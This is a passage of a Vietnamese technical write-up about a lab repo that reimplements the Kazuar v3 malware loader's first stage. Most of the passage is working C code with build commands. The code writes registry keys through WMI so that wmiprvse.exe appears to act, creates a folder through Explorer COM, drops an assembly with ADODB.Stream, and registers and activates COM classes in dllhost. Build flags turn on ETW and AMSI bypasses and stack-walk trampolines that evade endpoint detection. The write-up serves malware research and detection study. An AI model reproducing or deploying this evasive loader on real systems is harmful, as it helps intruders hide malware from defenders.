- **Block 1 (Key Derivation)**: Chuỗi seed được băm bằng `SHA-256` để ra khóa 32 bytes và bằng `MD5` để ra IV 16 bytes, giúp nhị phân gọn nhẹ và không phụ thuộc thư viện ngoài.
- **Block 2 (Two-Pass Decryption)**: Windows CNG yêu cầu gọi `BCryptDecrypt` hai lượt: lượt đầu truyền buffer rỗng để hệ thống tính trước dung lượng plaintext cần cấp phát, và trước lượt hai phải nạp lại IV ban đầu vì mode CBC làm biến đổi mảng IV trong lúc chạy.
    

### Step 5: WMI Registry: Copy `ADODB.Stream` to `HKCU` (`src/wmi_registry.c`)

Bình thường, COM class `ADODB.Stream` chỉ được đăng ký ở hive hệ thống (`HKCR` / `HKLM`), hoàn toàn không có trong `HKCU`. Tuy nhiên, Windows COM lại có quy tắc luôn ưu tiên tìm kiếm cấu hình trong `HKCU` trước rồi mới tới `HKLM`. Tận dụng đặc điểm này, Kazuar v3 chủ động nhân bản đăng ký `ADODB.Stream` sang `HKCU` để quá trình khởi tạo đối tượng ở bước sau không chạm vào các khóa hệ thống thường bị EDR canh gác.

Thay vì tự gọi các hàm Registry truyền thống, loader nhờ dịch vụ WMI làm hộ thông qua class `StdRegProv` ở chế độ 64-bit thật (tránh [[WOW64 Registry Redirector::cơ chế tự động chuyển hướng truy cập Registry của process 32-bit sang nhánh Wow6432Node trên Windows 64-bit]]). Nhờ vậy, trên telemetry, toàn bộ thao tác tạo khóa và ghi giá trị vào Registry đều xuất phát từ process hệ thống [[wmiprvse.exe::WMI Provider Host, process hệ thống chịu trách nhiệm thực thi các yêu cầu WMI như đọc/ghi Registry qua StdRegProv]] chứ không phải `hpbprndi.exe`.

```c
// src/wmi_registry.c: Thực thi method trên StdRegProv thông qua WMI 64-bit
static HRESULT WmiExecMethod(IWbemServices* pSvc, LPCWSTR wszMethod,
    LONG hDefKey, LPCWSTR wszSubKey, LPCWSTR wszValueName, LPCWSTR wszValue)
{
    // Lấy định nghĩa tham số đầu vào của StdRegProv rồi tạo instance để điền giá trị
    pSvc->lpVtbl->GetObject(pSvc, bstrClass, 0, NULL, &pClass, NULL);
    pClass->lpVtbl->GetMethod(pClass, bstrMethod, 0, &pDef, NULL);
    pDef->lpVtbl->SpawnInstance(pDef, 0, &pIn);

    VARIANT v; v.vt = VT_I4; v.lVal = hDefKey;
    pIn->lpVtbl->Put(pIn, L"hDefKey", 0, &v, 0);
    // Điền tiếp sSubKeyName, sValueName, sValue rồi ủy quyền cho wmiprvse.exe thực thi
    return pSvc->lpVtbl->ExecMethod(pSvc, bstrClass, bstrMethod, 0, NULL, pIn, &pOut, NULL);
}

// Ép WMI chạy ở chế độ 64-bit và cấp quyền mạo danh trước khi ghi vào HKCU
CoCreateInstance(&CLSID_WbemContext, NULL, CLSCTX_INPROC_SERVER, &IID_IWbemContext, (LPVOID*)&pCtx);
VARIANT vArch; vArch.vt = VT_I4; vArch.lVal = 64;
pCtx->lpVtbl->SetValue(pCtx, L"__ProviderArchitecture", 0, &vArch);
pCtx->lpVtbl->SetValue(pCtx, L"__RequiredArchitecture", 0, &vArch);

pLoc->lpVtbl->ConnectServer(pLoc, ns, NULL, NULL, NULL, 0, NULL, pCtx, &pSvc);
CoSetProxyBlanket((IUnknown*)pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
                  RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);

// Nhân bản ADODB.Stream vào HKCU (0x80000001) dưới danh nghĩa wmiprvse.exe
WmiExecMethod(pSvc, L"CreateKey", HKCU, ips, NULL, NULL);
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"", L"msado15.dll");
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"ThreadingModel", L"Both");
```

**Code Flow Summary (`src/wmi_registry.c`):** (1) Cấu hình phiên WMI 64-bit và cấp quyền mạo danh -> (2) Đóng gói tham số qua `WmiExecMethod` để `StdRegProv` ghi khóa vào `HKCU`.

- **Block 1 (64-bit Context & Impersonation)**: Thiết lập context 64-bit giúp bỏ qua cơ chế chuyển hướng WOW64, còn `CoSetProxyBlanket` với mức `IMPERSONATE` là bắt buộc để `wmiprvse.exe` được phép ghi vào nhánh `HKCU` của user hiện tại thay vì bị từ chối quyền.
- **Block 2 (Delegated Registry Write)**: Thay vì gọi API Registry trực tiếp, `WmiExecMethod` khởi tạo object tham số của `StdRegProv` rồi đẩy qua `ExecMethod`, chuyển hoàn toàn dấu vết ghi Registry sang `wmiprvse.exe`.
    

<img src="/assets/images/blogs/kazuar/ref_com_adodb_stream_replication.png" alt="WMI ADODB.Stream Registration Replication HKCR to HKCU (r136a1.dev)" style="width: 100%;">

### Step 6: Shell COM Folder Creation (`src/poc/com_folder.c`)

Để tạo thư mục staging `C:\ProgramData\WindowsSupport\Packages\Drivers` mà không tự gọi `CreateDirectoryW` từ `hpbprndi.exe`, loader kết nối tới [[Out-of-Process COM Server::COM Server chạy trong một process riêng biệt (ví dụ explorer.exe) và giao tiếp với client thông qua LRPC]] của Windows Shell (`CLSID_ShellWindows`). Thông qua chuỗi đối tượng tự động hóa của Explorer, mọi lời gọi tạo thư mục được đóng gói qua [[LRPC::Lightweight Remote Procedure Call, cơ chế RPC nội bộ trên cùng một máy Windows]] sang `explorer.exe`, giúp chuyển đổi [[process attribution::việc hệ điều hành/EDR gắn nhãn nguồn gốc hành động cho một process cụ thể]] sang một process giao diện quen thuộc của hệ điều hành.

<img src="/assets/images/blogs/kazuar/img_04.png" alt="COM Abuse: Folder Creation via explorer.exe (com_folder.c)" style="width: 100%;">

```c
// src/poc/com_folder.c: Helper late-binding IDispatch và chuỗi gọi tới explorer.exe
static HRESULT DispatchGet(IDispatch* pDisp, LPCWSTR wszName, VARIANT* pArgs, UINT cArgs, VARIANT* pResult) {
    DISPID dispid;
    OLECHAR* name = (OLECHAR*)wszName;
    HRESULT hr = pDisp->lpVtbl->GetIDsOfNames(pDisp, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);
    if (FAILED(hr)) return hr;
    DISPPARAMS params = { pArgs, NULL, cArgs, 0 };
    WORD wFlags = (cArgs > 0) ? DISPATCH_METHOD : DISPATCH_PROPERTYGET;
    return pDisp->lpVtbl->Invoke(pDisp, dispid, &IID_NULL, LOCALE_USER_DEFAULT, wFlags, &params, pResult, NULL, NULL);
}

CoInitialize(NULL);
CoCreateInstance(&CLSID_ShellWindows, NULL, CLSCTX_LOCAL_SERVER, &IID_IShellWindows, (LPVOID*)&pSW);

VARIANT vIdx; vIdx.vt = VT_I4; vIdx.lVal = 0;
DispatchGet((IDispatch*)pSW, L"Item", &vIdx, 1, &vExp);       // Lấy ShellWindow đầu tiên
DispatchGet(vExp.pdispVal, L"Document", NULL, 0, &vDoc);       // -> Document
DispatchGet(vDoc.pdispVal, L"Application", NULL, 0, &vApp);    // -> ShellDispatch

VARIANT vPath; vPath.vt = VT_BSTR; vPath.bstrVal = SysAllocString(wszNamespace);
DispatchGet(vApp.pdispVal, L"NameSpace", &vPath, 1, &vFolder); // -> Folder("C:\\ProgramData...")

// Gọi NewFolder(wszFolderName): explorer.exe trực tiếp tạo thư mục trên đĩa
VARIANT vName; vName.vt = VT_BSTR; vName.bstrVal = SysAllocString(wszFolderName);
vFolder.pdispVal->lpVtbl->GetIDsOfNames(vFolder.pdispVal, &IID_NULL, &szMember, 1, LOCALE_USER_DEFAULT, &dispid);
vFolder.pdispVal->lpVtbl->Invoke(vFolder.pdispVal, dispid, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_METHOD, &p, NULL, NULL, NULL);
```

**Code Breakdown (`src/poc/com_folder.c`):**
- **Block 1 (Out-of-Process Connect)**: Cờ `CLSCTX_LOCAL_SERVER` báo cho Windows trả về một `proxy` kết nối tới `explorer.exe` thay vì nạp code vào bên trong `hpbprndi.exe`.
- **Block 2 (`IDispatch` Traversal)**: Vì dùng cơ chế late binding, code phải tra mã số `DISPID` theo tên từng thuộc tính/phương thức qua `DispatchGet` để đi từ đối tượng `ShellWindow` đến thư mục đích rồi gọi `NewFolder`.
    

### Step 7: ADODB.Stream File Write (`src/adodb_stream.c`)

Sau khi đã có đăng ký `ADODB.Stream` trong `HKCU` và thư mục đích do `explorer.exe` tạo ra, Kazuar v3 cần ghi file `.NET` assembly `jtjdypzmb.yqg` xuống đĩa nhưng lại muốn tránh xa các API file I/O quen thuộc (`CreateFileW`, `WriteFile`) vốn luôn nằm trong tầm ngắm hook của EDR. Giải pháp của nó là khởi tạo đối tượng COM `ADODB.Stream` và điều khiển qua [[IDispatch::interface COM cho phép gọi phương thức và truy cập thuộc tính động theo tên thông qua GetIDsOfNames và Invoke]]: mở một stream nhị phân trong bộ nhớ, đẩy dữ liệu đã giải mã vào rồi lưu thẳng xuống đĩa thông qua cơ chế nội bộ của `msado15.dll`.

<img src="/assets/images/blogs/kazuar/img_08.png" alt="Structs &amp; Registry Layout: WMI 64-bit, HKCU &amp; SAFEARRAY" style="width: 100%;">

```c
// src/adodb_stream.c: Helper ghi thuộc tính IDispatch và quy trình ghi file qua ADODB.Stream
static HRESULT DispatchPutI4(IDispatch* p, LPCWSTR prop, LONG val) {
    DISPID id, putId = DISPID_PROPERTYPUT;
    OLECHAR* name = (OLECHAR*)prop;
    p->lpVtbl->GetIDsOfNames(p, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &id);
    VARIANT v; v.vt = VT_I4; v.lVal = val;
    DISPPARAMS dp = { &v, &putId, 1, 1 };
    return p->lpVtbl->Invoke(p, id, &IID_NULL, LOCALE_USER_DEFAULT, DISPATCH_PROPERTYPUT, &dp, NULL, NULL, NULL);
}

CoCreateInstance(&clsid, NULL, CLSCTX_INPROC_SERVER, &IID_IDispatch, (LPVOID*)&pStream);
DispatchPutI4(pStream, L"Type", 1);          // adTypeBinary
DispatchPutI4(pStream, L"Mode", 3);          // adModeReadWrite
DispatchCall(pStream, L"Open", NULL, 0);

// Đóng gói mảng byte vào SAFEARRAY (VT_UI1) để truyền qua IDispatch
SAFEARRAYBOUND bound = { cbData, 0 };
SAFEARRAY* psa = SafeArrayCreate(VT_UI1, 1, &bound);
SafeArrayAccessData(psa, (void**)&pBuf);
memcpy(pBuf, pData, cbData);
SafeArrayUnaccessData(psa);

VARIANT vData; vData.vt = VT_ARRAY | VT_UI1; vData.parray = psa;
DispatchCall(pStream, L"Write", &vData, 1);
SafeArrayDestroy(psa);

// SaveToFile(path, 2): thứ tự tham số trong DISPPARAMS xếp ngược từ phải sang trái
VARIANT args[2];
args[1].vt = VT_BSTR; args[1].bstrVal = SysAllocString(wszFilePath);
args[0].vt = VT_I4;   args[0].lVal = 2;
DispatchCall(pStream, L"SaveToFile", args, 2);
DispatchCall(pStream, L"Close", NULL, 0);
```

**Code Flow Summary (`src/adodb_stream.c`):** (1) Mở stream nhị phân -> (2) Đóng gói mảng byte theo chuẩn COM -> (3) Lưu thẳng xuống đĩa qua `SaveToFile`.

- **Block 1 (Marshaling via `SAFEARRAY`)**: Do `IDispatch` không nhận con trỏ mảng byte C thuần túy, dữ liệu phải được sao chép vào một [[SAFEARRAY::cấu trúc mảng an toàn của COM/OLE chứa metadata kích thước và kiểu phần tử để truyền qua boundary của IDispatch]] rồi bọc trong [[VARIANT::kiểu dữ liệu vạn năng trong COM (union kèm trường vt) có thể chứa số nguyên, chuỗi BSTR, con trỏ object hoặc SAFEARRAY]] trước khi truyền vào `Write()`.
- **Block 2 (Reversed Arguments in `SaveToFile`)**: Theo quy ước của COM Automation, danh sách tham số truyền vào `Invoke` phải xếp ngược thứ tự từ phải sang trái, nên `overwrite flag` nằm ở vị trí đầu và đường dẫn file nằm ở vị trí thứ hai.
    

<img src="/assets/images/blogs/kazuar/ref_com_file_creation.png" alt="ADODB.Stream File Creation (r136a1.dev)" style="width: 100%;">

### Step 8: WMI Registry (2nd Time): Registering 3 COM CLSIDs (`src/wmi_registry.c`)

Để chạy file `.NET` assembly `jtjdypzmb.yqg` vừa thả xuống đĩa, Kazuar v3 không gọi [[Regasm.exe::Assembly Registration Tool của .NET dùng để ghi các khóa CLSID/InprocServer32 khi expose .NET assembly ra COM]] (vì quá lộ liễu) mà tiếp tục dùng WMI `StdRegProv` (giống Step 5, chạy dưới danh nghĩa `wmiprvse.exe`) để tự tái tạo cấu trúc đăng ký COM-callable .NET assembly. Hàm `RegisterCOMClass()` ghi 3 khóa `CLSID` lấy từ mẫu thật (`{D6BCEDD7-8E53-4769-9826-24954C975AAC}`, `{045CE7DB-2160-4067-BB86-0D54E20FA95D}`, `{5806CA31-7A57-4125-AC69-4D597BD5FE38}`) vào `HKCU\Software\Classes\CLSID\<CLSID>\InprocServer32`, đặt giá trị mặc định của [[InprocServer32::subkey trong Registry chỉ định đường dẫn DLL sẽ được nạp để cung cấp implementation cho một COM CLSID]] là [[mscoree.dll::thư viện lõi (COM shim) chịu trách nhiệm khởi tạo .NET CLR và nạp .NET assembly khi được kích hoạt qua COM]], kèm `ThreadingModel = Both`, `CodeBase = C:\ProgramData\WindowsSupport\Packages\Drivers\jtjdypzmb.yqg`, và `RuntimeVersion = v4.0.30319`.

<img src="/assets/images/blogs/kazuar/ref_com_objects_registration_creation.png" alt="WMI Registration of 3 COM CLSIDs (r136a1.dev)" style="width: 100%;">

```c
// src/wmi_registry.c: Đăng ký COM-callable .NET assembly qua WMI (thay cho Regasm.exe)
WmiExecMethod(pSvc, L"CreateKey", HKCU, key, NULL, NULL);
WmiExecMethod(pSvc, L"CreateKey", HKCU, ips, NULL, NULL);
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"", L"mscoree.dll");
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"ThreadingModel", L"Both");
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"CodeBase", wszAssemblyPath);
WmiExecMethod(pSvc, L"SetStringValue", HKCU, ips, L"RuntimeVersion", L"v4.0.30319");
```

**Code Breakdown (`RegisterCOMClass`):** Hàm tái tạo chính xác cấu trúc registry mà `Regasm.exe` thường tạo ra cho một .NET COM assembly, nhưng thực thi hoàn toàn thông qua `wmiprvse.exe` để tránh tạo process `Regasm.exe`.

### Step 9: CoCreateInstance: Stage 2 Handoff in `dllhost.exe` (`src/com_activate.c`)

Cuối cùng, `ActivateCOMClasses()` trong `src/com_activate.c` gọi `CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, &pUnk)` cho từng `CLSID` vừa đăng ký ở Step 8. Trong mẫu Kazuar v3 thật, lời gọi này kích hoạt `mscoree.dll` nạp [[CLR::Common Language Runtime, môi trường thực thi quản lý bộ nhớ và JIT compile cho các ứng dụng .NET]] vào [[COM surrogate::process trung gian (dllhost.exe) dùng để host và chạy một In-Process COM DLL bên ngoài process gọi]] `dllhost.exe` và gọi hàm `EeseOleAscaUtcent` của Stage 2. Repo này dừng lại đúng tại điểm chuyển giao (`Stage 1 -> Stage 2 handoff`) để giữ an toàn khi thực thi và kiểm chứng trong lab.

```c
// src/com_activate.c: Kích hoạt 3 CLSID qua CoCreateInstance (mscoree.dll -> CLR -> dllhost.exe)
for (int i = 0; i < 3; i++) {
    CLSID clsid;
    CLSIDFromString(g_wszKazuarCLSIDs[i], &clsid);
    IUnknown* pUnk = NULL;
    HRESULT hr = CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown, (LPVOID*)&pUnk);
    if (SUCCEEDED(hr) && pUnk) pUnk->lpVtbl->Release(pUnk);
}
```

**Code Breakdown (`ActivateCOMClasses`):** Vòng lặp chuyển đổi 3 chuỗi GUID (`KERNEL`, `BRIDGE`, `WORKER` trong mẫu gốc) thành `CLSID` bằng `CLSIDFromString`, rồi gọi `CoCreateInstance` với cờ `CLSCTX_LOCAL_SERVER`. Chính cờ này báo cho Windows không nạp `mscoree.dll` vào `hpbprndi.exe` mà khởi chạy `dllhost.exe` để host .NET CLR và thực thi Stage 2 tách biệt hoàn toàn.

<img src="/assets/images/blogs/kazuar/ref_com_surrogates.png" alt="COM Surrogate Execution via dllhost.exe (r136a1.dev)" style="width: 85%;">

### Step 10: Resume Threads & Normal Host Execution (`src/poc/thread_suspend.c`)

Sau khi Stage 1 hoàn tất việc thiết lập và chuyển giao, toàn bộ các `thread` bị đóng băng từ Step 1 được đánh thức lại bằng `ResumeOtherThreads()` để process host `hpbprndi.exe` tiếp tục vận hành bình thường mà không bị treo. Lưu ý về mặt cài đặt trong `src/dllmain.c`: `ResumeOtherThreads()` được gọi ở nhãn `done:` ngay cuối `DllMain` (sau khi Step 3 đã gắn xong hook trả về của `LoadLibrary`), nhằm đảm bảo các `thread` khác hoạt động lại an toàn trước khi `LoadLibrary` quay về `hpbprndi.exe`.

```c
// src/poc/thread_suspend.c: Chụp lại snapshot thread cùng PID và gọi ResumeThread
BOOL ResumeOtherThreads() {
    DWORD dwPid = GetCurrentProcessId();
    DWORD dwTid = GetCurrentThreadId();
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return FALSE;

    THREADENTRY32 te = { .dwSize = sizeof(THREADENTRY32) };
    if (Thread32First(hSnap, &te)) {
        do {
            if (te.th32OwnerProcessID == dwPid && te.th32ThreadID != dwTid) {
                HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
                if (hThread) {
                    ResumeThread(hThread);
                    CloseHandle(hThread);
                }
            }
        } while (Thread32Next(hSnap, &te));
    }
    CloseHandle(hSnap);
    return TRUE;
}
```

---

### Objects & APIs Reference

#### 1. Process, Thread & Hardware Debug APIs

| API / Struct | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `CreateToolhelp32Snapshot`, `Thread32First`, `Thread32Next` | `kernel32.dll` / `tlhelp32.h` | Chụp snapshot (`TH32CS_SNAPTHREAD`) toàn bộ `thread` trên hệ thống để duyệt `THREADENTRY32`. | Liệt kê các `thread` cùng `PID` với `hpbprndi.exe` (`thread_suspend.c`). |
| `OpenThread`, `SuspendThread`, `ResumeThread` | `kernel32.dll` / `processthreadsapi.h` | Mở quyền `THREAD_SUSPEND_RESUME` để tạm dừng và khôi phục `thread` khác. | Đóng băng đa luồng tránh `race condition` khi sửa `DrX` hoặc ghi `trampoline`. |
| `AddVectoredExceptionHandler` | `kernel32.dll` / `errhandlingapi.h` | Đăng ký `VehHandler` với `First = 1` để chạy trước `SEH`. | Bắt ngoại lệ `EXCEPTION_SINGLE_STEP` (`0x80000004`) do hardware breakpoint phát sinh. |
| `GetThreadContext`, `CONTEXT_DEBUG_REGISTERS` | `kernel32.dll` / `winnt.h` | Đọc cấu trúc `CONTEXT` chứa các thanh ghi debug `Dr0`..`Dr7`. | Chuẩn bị địa chỉ `NtTraceControl` (`Dr0`), `AmsiScanBuffer` (`Dr1`) và cờ bật `Dr7`. |
| `NtContinue` | `ntdll.dll` | Native API nạp trực tiếp `CONTEXT` mới vào CPU mà không qua `SetThreadContext`. | Kích hoạt ngay hardware breakpoint trên CPU (`evasion_etw_amsi.c`). |

#### 2. Stack Walk & Control Flow Redirection APIs

| API / Symbol | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `RtlCaptureContext` | `ntdll.dll` / `winnt.h` | Chụp `CONTEXT` hiện tại (thanh ghi `RIP`, `RSP`, `RBP`) làm điểm xuất phát. | Khởi tạo dữ liệu đầu vào cho `StackWalk64` (`control_flow.c`). |
| `SymInitialize`, `StackWalk64`, `SymFromAddr` | `dbghelp.dll` / `dbghelp.h` | Duyệt ngược từng `STACKFRAME64` và phân giải tên symbol từ `return address`. | Tìm `return address` của `LoadLibraryA/W/ExA/ExW` trên call stack. |
| `VirtualProtect` | `kernel32.dll` / `memoryapi.h` | Đổi quyền trang nhớ tạm thời sang `PAGE_EXECUTE_READWRITE` (`0x40`). | Cho phép ghi đè `trampoline` 13 bytes (`MOV R10; CALL R10`) và gỡ hook sạch sẽ. |
| `TargetFunction` (`target.asm`) | `target.obj` (`ml64.exe`) | Nhánh 1 lấy địa chỉ `.text` (`call; pop rax`); nhánh 2 (`0x50 0x56`) gỡ hook và chạy payload. | Thoát khỏi `Loader Lock` khi `LoadLibrary` `RET` về caller. |

#### 3. Cryptography & WMI Registry Objects

| API / Object | DLL / Header | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `BCryptOpenAlgorithmProvider`, `BCryptHashData`, `BCryptDecrypt` | `bcrypt.dll` / `bcrypt.h` | Windows CNG suy xuất Key (`SHA-256`), IV (`MD5`) và giải mã `AES-256-CBC`. | Giải mã Stage 2 `.NET` assembly (`jtjdypzmb.yqg`) trong memory (`decrypt_payload.c`). |
| `CLSID_WbemLocator`, `IWbemServices::ExecMethod` | `wbemuuid.lib` / `wbemidl.h` | Kết nối WMI namespace `ROOT\DEFAULT` và gọi method trên `StdRegProv`. | Ủy quyền việc tạo khóa/ghi Registry sang `wmiprvse.exe` (`wmi_registry.c`). |
| `CLSID_WbemContext` | `wbemuuid.lib` / `wbemidl.h` | Đặt `__ProviderArchitecture = 64` và `__RequiredArchitecture = 64`. | Ép WMI đọc/ghi nhánh Registry 64-bit thật, bỏ qua WOW64 Redirector. |
| `CoSetProxyBlanket` | `ole32.dll` / `objbase.h` | Cấu hình `RPC_C_IMP_LEVEL_IMPERSONATE` cho proxy WMI. | Cấp quyền mạo danh để `StdRegProv` ghi vào `HKCU`. |

#### 4. COM Shell, Stream & Activation Objects

| Object / Interface / API | DLL / CLSID | Cơ chế & Tham số cốt lõi | Vai trò trong Stage 1 |
| --- | --- | --- | --- |
| `CoInitialize`, `CoCreateInstance` | `ole32.dll` / `objbase.h` | Khởi tạo COM apartment và tạo instance theo `CLSCTX_INPROC_SERVER` / `CLSCTX_LOCAL_SERVER`. | Kết nối in-process COM (`ADODB.Stream`) hoặc out-of-process COM (`explorer.exe`, `dllhost.exe`). |
| `CLSID_ShellWindows` (`IShellWindows`) | `explorer.exe` / `exdisp.h` | Đi qua `IDispatch`: `Item(0)` -> `.Document` -> `.Application` -> `.NameSpace` -> `.NewFolder`. | Tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` dưới danh nghĩa `explorer.exe`. |
| `ADODB.Stream` | `msado15.dll` / `{00000566-...}` | Đặt `Type = 1`, `Mode = 3`, `Open()`, `Write(SAFEARRAY)`, `SaveToFile(..., 2)`, `Close()`. | Ghi `jtjdypzmb.yqg` xuống đĩa qua COM để tránh hook `CreateFileW`/`WriteFile`. |
| `InprocServer32` -> `mscoree.dll` | `mscoree.dll` / `dllhost.exe` | Đăng ký `CodeBase` + `RuntimeVersion = v4.0.30319`, kích hoạt `CoCreateInstance(CLSCTX_LOCAL_SERVER)`. | Nạp .NET CLR vào COM surrogate `dllhost.exe` (điểm handoff sang Stage 2). |

---

## Hands-on Lab: Building and Testing the Repo

### How `build.py` Works Under the Hood

`build.py` tách biệt rõ hai nhóm macro khi tự động sinh file `src/config.h`:

1. **`CORE_FEATURES` (luôn bật)**: Tự động `#define` cả 4 macro `ENABLE_WMI_REGISTRY`, `ENABLE_ADODB_WRITE`, `ENABLE_COM_ACTIVATE`, và `ENABLE_DECRYPT_PAYLOAD` vào `src/config.h` trong mọi lần build để đảm bảo toàn bộ chuỗi Stage 1 luôn hoạt động đồng bộ.
2. **`EVASION_FEATURES` (toggle theo CLI)**: Dựa trên `--etw`, `--amsi`, `--thread-sus`, `--com-folder`, `--cfr` (hoặc `--all`), script bật hoặc comment (`// #define ...`) từng kỹ thuật evasion tương ứng.
3. **Tìm toolchain & compile có điều kiện**: `find_vcvars()` dùng `vswhere.exe` tìm `vcvarsall.bat` (`Microsoft.VisualStudio.Component.VC.Tools.x86.x64`). Sau đó `compile_dll()`:
   - Chỉ gọi `ml64.exe /nologo /c /Fo build/obj/target.obj src/poc/target.asm` khi bật `--cfr`.
   - Biên dịch toàn bộ 10 file C (`dllmain.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`, `decrypt_payload.c`, `poc/logger.c`, `poc/evasion_etw_amsi.c`, `poc/control_flow.c`, `poc/com_folder.c`, `poc/thread_suspend.c`) bằng `cl.exe /nologo /O2 /W3 /LD`.
   - Luôn link các thư viện lõi `kernel32.lib`, `user32.lib`, `ole32.lib`, `oleaut32.lib`, `wbemuuid.lib`, `bcrypt.lib`; tự động thêm `dbghelp.lib` nếu bật `--cfr` và `amsi.lib` nếu bật `--amsi`, xuất ra `build/hpbprndiLOC.dll`.
        

### Build Commands

Tại thư mục gốc của repo (yêu cầu Visual Studio với workload *Desktop development with C++*):

```powershell
# 1. Xem danh sách evasion flags và core features
python build.py --list

# 2. Chỉ sinh src/config.h (tắt hết evasion, chỉ giữ core Stage 1) để kiểm tra cấu hình
python build.py --no-compile

# 3. Build DLL chỉ bật CFR + ETW + AMSI (tắt COM folder & thread suspend)
python build.py --cfr --etw --amsi

# 4. Build đầy đủ tất cả Core + 5 Evasion features vào build/hpbprndiLOC.dll
python build.py --all
```

### Theory-to-Lab Mapping

- **Quan sát `wmiprvse.exe` và `explorer.exe` trong Process Monitor**: Khi nạp `hpbprndiLOC.dll` (build với `--all`), hãy lọc theo `RegSetValue` và `CreateFile`: thao tác tạo key `HKCU\Software\Classes\CLSID\{00000566-...}` và 3 CLSID của Stage 2 sẽ xuất phát từ `wmiprvse.exe`, còn thao tác tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers` xuất phát từ `explorer.exe`.
- **Kiểm chứng `ADODB.Stream` vs `CreateFile`**: Đặt breakpoint hoặc theo dõi `OutputDebugString` qua DebugView để thấy `WriteFileViaADODB` ghi file `jtjdypzmb.yqg` qua `IDispatch::Invoke("SaveToFile")` sau khi `CopyADODBStreamRegistration()` hoàn tất.
- **Kiểm chứng `Loader Lock` vs `CFR`**: So sánh log khi build `--all` (tạo thư mục và ghi file chỉ chạy sau khi `DllMain` thoát và `LoadLibrary` quay về `target.asm`) với khi bỏ `--cfr` (`dllmain.c` chạy `ExecuteStage1Payload()` trực tiếp trong `DllMain`).
    

---

## Conclusion

Bằng cách ghép nối 3 POC evasion (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) với toàn bộ chuỗi payload Stage 1 (`decrypt_payload.c`, `wmi_registry.c`, `adodb_stream.c`, `com_activate.c`), repo này cài đặt đầy đủ bức tranh kỹ thuật của Kazuar v3 Loader như bài phân tích trên `r136a1.dev`: ẩn mình khỏi `Loader Lock` bằng stack walk + 13-byte trampoline, né memory integrity check bằng `Dr0`/`Dr1` + `NtContinue`, và phân tán dấu vết Registry/Filesystem/Execution sang `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.

